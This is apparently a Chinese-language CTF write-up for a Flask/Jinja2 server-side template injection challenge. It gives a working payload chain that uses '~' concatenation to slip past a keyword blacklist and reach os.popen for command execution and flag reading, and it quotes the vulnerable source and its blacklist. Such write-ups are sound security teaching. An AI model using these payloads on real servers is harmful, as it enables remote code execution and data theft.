---
title: "NovaCTF_GreetingCards 题解"
date: 2026-12-02 19:17
categories: "CTF"
tags: ["NovaCTF", "SSTI", "Web", "Writeup"]
description: "Online Greeting Cards 100 pts · medium · by admin12234 Our online greeting card studio let…"
---
## 原题

> Online Greeting Cards
> 100 pts · medium · by admin12234
> 
> Our online greeting card studio lets you design and preview personalized cards in real time.
> 
> To keep pranksters out, the developer added a strict keyword filter. Can you bypass the blacklist and uncover the secret hidden on the server?
> 
> https://converter-justify-never-equation.trycloudflare.com

## 翻译

| 英文                                                                                          | 中文                       |
| ------------------------------------------------------------------------------------------- | ------------------------ |
| Online Greeting Cards                                                                       | 在线贺卡                     |
| Our online greeting card studio lets you design and preview personalized cards in real time | 贺卡工作室，可以实时设计并预览个性化卡片     |
| To keep pranksters out, the developer added a strict keyword filter                         | 为了防住捣乱的人，开发者加了一个严格的关键词过滤 |
| Can you bypass the blacklist and uncover the secret hidden on the server                    | 能不能绕过黑名单，找出服务器上藏着的秘密     |

**全程只需要浏览器**。姓名框会被拼进服务端模板执行（SSTI），黑名单只挡「原始字符串里连续出现的关键词」，而 Jinja 的 `~` 是渲染时才拼接的——把词拆开写，过滤看不见，引擎照样拼回去。

## 一、打开页面

```
https://converter-justify-never-equation.trycloudflare.com
```

页面只有两个输入框：

```
Recipient Name      ← 攻击点
Greeting Message    ← 随便填 hi，别带黑名单词
[ Preview Card ]
```

提交后卡片标题是 `Greeting card for <姓名>`，正文是 `<祝福语>`。

## 二、确认模板注入

姓名框填：

```
{{7*7}}
```

标题变成：

```
Greeting card for 49
```

再填 `{{7*'7'}}`，标题变成 `7777777`（Jinja 里字符串乘数字是重复）。

正常的贺卡网站会把 `{{7*7}}` 原样显示出来；这里它把 `7*7` **算出来**了，说明姓名被拼进模板，交给了 Jinja 执行。

## 三、撞黑名单

姓名框填：

```
flag
```

页面出现红框：

```
Forbidden keyword detected!
```

再依次试 `config`、`os`、`class`、`system`、`popen`、`read`、`attr`、`request`、`self`、`lipsum`，全是同一个红框。

从行为上看，它就是在**原始字符串里找子串**，而且不分大小写：

| 输入                | 结果  | 说明               |
| ----------------- | --- | ---------------- |
| `xxflagxx`        | 拦   | 不认单词边界，字符串中间出现也算 |
| `FLAG` / `FlAg`   | 拦   | 大小写不敏感           |
| `fl ag` / `fl~ag` | 放行  | 拆开之后，连续的子串不存在    |

精确到代码，是后面拿到命令执行后 `cat app.py` 读到的——一行 `not any(bad in payload.lower() for bad in BLACKLIST)`，原文贴在文末附录。

## 四、绕过：让关键词不连续

Jinja 的 `~` 是字符串拼接，**渲染的时候才求值**：

| 输入里写               | 渲染结果          |
| ------------------ | ------------- |
| `'__glo'~'bals__'` | `__globals__` |
| `'o'~'s'`          | `os`          |
| `'po'~'pen'`       | `popen`       |
| `'re'~'ad'`        | `read`        |

你发出去的原文里，`globals`、`os`、`popen`、`read` 一次都没连续出现过，过滤器看不见；Jinja 渲染时又把它们拼回整词。

## 五、找一个没被拉黑的入口

姓名框填：

```
{{url_for}}
```

标题显示：

```
<bound method Flask.url_for of <Flask 'app'>>
```

`url_for` 是 Flask 自动注入模板的全局函数，而且**不在黑名单里**（`request`、`config`、`self`、`lipsum` 这些常见入口都被封了）。

## 六、从它身上摸到 os

先确认能拿到它的全局变量表：

```
{{url_for['__glo'~'bals__']|length}}
```

标题显示 `66`——拿到了那个字典。Jinja 里 `对象['属性名']` 取不到下标时会退化成 `getattr`，所以函数对象也能这么取属性。

里面正好有 `os`（Flask 启动时就 import 了）：

```
{{url_for['__glo'~'bals__']['o'~'s']}}
```

标题显示：

```
<module 'os' (frozen)>
```

## 七、执行命令

```
{{url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('id')['re'~'ad']()}}
```

标题显示：

```
uid=1000(ctfuser) gid=1000(ctfuser) groups=1000(ctfuser)
```

`os.popen('id')` 执行命令并返回文件对象，`['read']()` 把输出读出来，模板把结果打进标题。

看一眼根目录：

```
{{url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('ls /')['re'~'ad']()}}
```

标题里列出（浏览器会把换行折成空格）：

```
app bin boot dev etc home lib lib64 media mnt opt proc root run sbin srv sys tmp usr var sec_d52e01d6.txt
```

## 八、读 flag

```
{{url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('cat /sec_d52e01d6.txt')['re'~'ad']()}}
```

标题显示：

```
NVR{ssti_bl4ckl1st_byp4ss_v14_attr_filter}
```

## 九、为什么整条链能通

| 层   | 行为                                                             |
| --- | -------------------------------------------------------------- |
| 过滤层 | 只检查**原始请求字符串**里有没有连续的关键词，大小写不敏感                                |
| 解析层 | Jinja 把 `~` 两侧拼起来，**渲染时**才得到 `__globals__`、`os`、`popen`、`read` |
| 缝隙  | 过滤器看到的是「没拼过的」，引擎执行的是「拼好的」                                      |

`url_for` 只是那个没被拉黑的入口；`__globals__` 是函数对象自带的「它所在模块的全局变量表」；`os` 早就被 Flask 启动时 import 进来了，所以不需要 `import`（这个词也在黑名单里），直接拿现成的用。

## 十、原理问答：这条链为什么成立

### Jinja 是什么

Flask 用的模板引擎。`{{ }}` 里是一段能求值的小表达式，`{% %}` 写逻辑。正常用法是“模板固定、数据填空”：

```python
render_template_string("Hello {{ name }}", name="Alice")   # 安全：name 只是数据
```

这题是：

```python
template = f"<h2>{name}</h2>"
render_template_string(template)      # 危险：name 变成了模板源码
```

用户输入从“数据”变成了“代码”，这就是 SSTI。

### Flask 是什么

Python 的 Web 框架：把 URL 绑到函数上（`@app.route`），替你处理 HTTP、表单、响应。它还往模板里自动注入一批全局对象——`url_for`、`config`、`request`、`session`、`g`、`lipsum`……这些就是模板里能随手够着的“起点”。

### 为什么从 url_for 开始

模板里能拿到的是**对象**：函数、实例、类。要命令执行，得先摸到一个**模块**（`os`、`subprocess`）。

Python 里从对象通往模块的桥有三条：

| 桥                                          | 谁有    | 这题能不能用                         |
| ------------------------------------------ | ----- | ------------------------------ |
| `__globals__`                              | 函数、方法 | ✅ 可用                           |
| `__class__` → `__mro__` → `__subclasses__` | 任何对象  | ❌ 三个词全在黑名单                     |
| `__self__`                                 | 绑定方法  | 能摸到 Flask app，但到模块还得绕回 globals |

黑名单把 class 那条路封死了，只剩“函数对象 → `__globals__`”这一条。`url_for` 正好满足三个条件：**模板里够得着、是函数、名字不在黑名单**（`request`、`config`、`lipsum`、`cycler` 都被拦了）。

### __globals__ 是什么

函数对象自带的属性，指向**定义它的那个模块的全局变量字典**：

```python
def f():
    pass

f.__globals__ is globals()    # True
```

`url_for` 定义在 Flask 的 helpers 模块，那个模块顶层 import 过 `os`，所以字典里有 `'os'`。它的价值就在于：**不用 import，直接取现成的**。

### os 和 popen 干了什么

`os` 是操作系统接口库（进程、文件、环境变量）。`os.popen(cmd)` 起一个 `/bin/sh -c cmd`，把子进程的 stdout 接进管道，返回文件对象，`.read()` 就是命令输出。

```python
os.popen("cat /sec_*.txt").read()      # 通配符由 shell 展开
```

对比 `os.system(cmd)`：它只返回退出码，输出写到服务器终端，网页上根本看不到——所以必须用 `popen` 这种能把输出接回来的。

### [] 和 () 的区别

```
url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('id')['re'~'ad']()
        取值            取值        取值       调用     取值      调用
```

- `[...]` 是**取**：Jinja 先试 `obj[key]`，失败就退化成 `getattr(obj, key)`；
- `(...)` 是**调用**：把取到的函数跑起来。

所以 `['po'~'pen']` 只是把 `os.popen` 这个函数取出来，真正执行的是后面的 `('id')`；最后那个 `()` 才是调用 `read`。

之所以用 `[]` 不用点，是因为属性名要**动态拼**：`.__globals__` 会把 `globals` 原样写进请求，被过滤；`['__glo'~'bals__']` 里没有连续的关键词。

### 为什么必须拆词

过滤器只看请求原文里的连续子串：

| 请求里写                 | 原文里有           | 结果  |
| -------------------- | -------------- | --- |
| `['__globals__']`    | `globals`      | 拦   |
| `['__glo'~'bals__']` | `glo`、`bals__` | 放行  |

Jinja 在渲染时才把两侧拼起来，所以拿到的仍然是 `__globals__`。**过滤器看的是“没拼过的”，引擎执行的是“拼好的”**——缝隙就在这里。

## 十一、一键复制：整条链

按顺序填进 `Recipient Name`，点 Preview：

```
{{7*7}}
```

```
{{url_for}}
```

```
{{url_for['__glo'~'bals__']|length}}
```

```
{{url_for['__glo'~'bals__']['o'~'s']}}
```

```
{{url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('id')['re'~'ad']()}}
```

```
{{url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('ls /')['re'~'ad']()}}
```

```
{{url_for['__glo'~'bals__']['o'~'s']['po'~'pen']('cat /sec_d52e01d6.txt')['re'~'ad']()}}
```

## 附：源码里的黑名单与漏洞点

拿 `cat app.py` 读出来的关键部分：

```python
BLACKLIST = [
    "class", "mro", "subclasses", "base", "init", "globals", "builtins",
    "import", "os", "system", "popen", "subprocess", "eval", "exec",
    "open", "read", "write", "request", "config", "application", "self",
    "attr", "getattr", "setattr", "format(", "chr(", "ord(",
    "lipsum", "cycler", "joiner", "namespace", "flag",
]

def is_safe(payload: str) -> bool:
    lowered = payload.lower()
    return not any(bad in lowered for bad in BLACKLIST)

# VULNERABILITY: User input is formatted directly into template string
template = f"""
<div class="card">
  <h2>Greeting card for {name}</h2>
  <p>{message}</p>
</div>
"""
rendered = render_template_string(template)
```

漏洞点和过滤逻辑都写在明面上：`f-string` 拼模板 + `render_template_string`，黑名单只在原始字符串上做子串匹配。

## flag

```
NVR{ssti_bl4ckl1st_byp4ss_v14_attr_filter}
```
